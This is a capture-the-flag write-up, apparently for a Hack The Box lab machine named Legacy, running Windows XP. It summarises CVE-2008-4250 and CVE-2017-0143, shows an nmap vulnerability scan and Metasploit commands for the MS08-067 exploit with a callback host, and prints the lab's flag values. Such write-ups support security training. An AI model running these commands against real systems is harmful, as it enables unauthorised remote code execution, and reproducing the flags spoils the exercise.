# Legacy Machine
![alt text](assets/image.png)

# Tools
- Nmap
- Matasploit

## Vuln
- CVE-2008-4250
- CVE-2017-0143

# Flags
- User Flag: e69af0e4f443de7e36876fda4ec7644f
- Root Flag: 993442d258b0e0ec917cae9e695d5713

# Practice
## Scanning
<pre>
$ nmap -sV -sC 10.10.10.4 -v --script=vuln
</pre>
### Results
![alt text](assets/image-1.png)
- OS: Windows XP
- PORT: 135, 139, 445 (tcp)
- Vuln: CVE-2008-4250, CVE-2017-0143

### CVE Analysis
#### CVE-2008-4250
🔥 Summary of CVE-2008-4250

- Severity: Critical

- Affected systems: Microsoft Windows 2000, XP, Server 2003, Vista, Server 2008

- Remote exploitation: Yes

- Authentication required: No – exploitable without logging in

- Vulnerability type: Remote Code Execution (buffer overflow in RPC handling)

🧨 Technical Details

- CVE-2008-4250 is a vulnerability in the Server Service of Windows (srvsvc.dll), which allows an attacker to send a specially crafted RPC request to execute arbitrary code remotely.

- The bug is due to a buffer overflow when handling certain specially crafted requests via named pipes (\pipe\srvsvc) over SMB (ports 139/445).

- The attacker does not need credentials, and successful exploitation grants SYSTEM-level access.

- This vulnerability was famously exploited by the Conficker worm, which spread globally by exploiting this flaw.

📚 Reference:
- https://nvd.nist.gov/vuln/detail/CVE-2008-4250
- https://msrc.microsoft.com/update-guide/vulnerability/MS08-067

#### CVE-2017-0143
🔥 Summary of CVE-2017-0143

- Severity: Critical

- Affected systems: Microsoft Windows XP through Windows 10, Windows Server 2003 through 2016

- Remote exploitation: Yes

- Authentication required: No

- Vulnerability type: Remote Code Execution (via SMBv1 – buffer overflow)

🧨 Technical Details

- CVE-2017-0143 is one of several vulnerabilities in the SMBv1 protocol stack, disclosed and patched in MS17-010.

- It stems from improper handling of specially crafted SMB packets, especially malformed Trans2 requests, leading to a buffer overflow in kernel space.

- The vulnerability was used by the NSA-developed exploit EternalBlue, later leaked by Shadow Brokers, and weaponized by WannaCry and NotPetya ransomware.

- Exploiting this vulnerability allows unauthenticated remote attackers to execute arbitrary code with kernel privileges, making it one of the most dangerous Windows RCE flaws in history.

📚 Reference:
- https://nvd.nist.gov/vuln/detail/CVE-2017-0143
- https://msrc.microsoft.com/update-guide/en-US/vulnerability/CVE-2017-0143
- https://docs.microsoft.com/en-us/security-updates/securitybulletins/2017/ms17-010

## Attack

### Start 
<pre>
msfconsole
search CVE-2008-4250
</pre>
![alt text](assets/image-2.png)

### Exploit 
<pre>
use exploit/windows/smb/ms08_067_netapi
set RHOST 10.10.10.4
set LHOST 10.10.14.27
run
</pre>
![alt text](assets/image-3.png)

# Find Flags 
- Root Flag: Documents and Settings/Administrator\Desktop\root.txt
- User Flag: Documents and Settings\john\Desktop\user.txt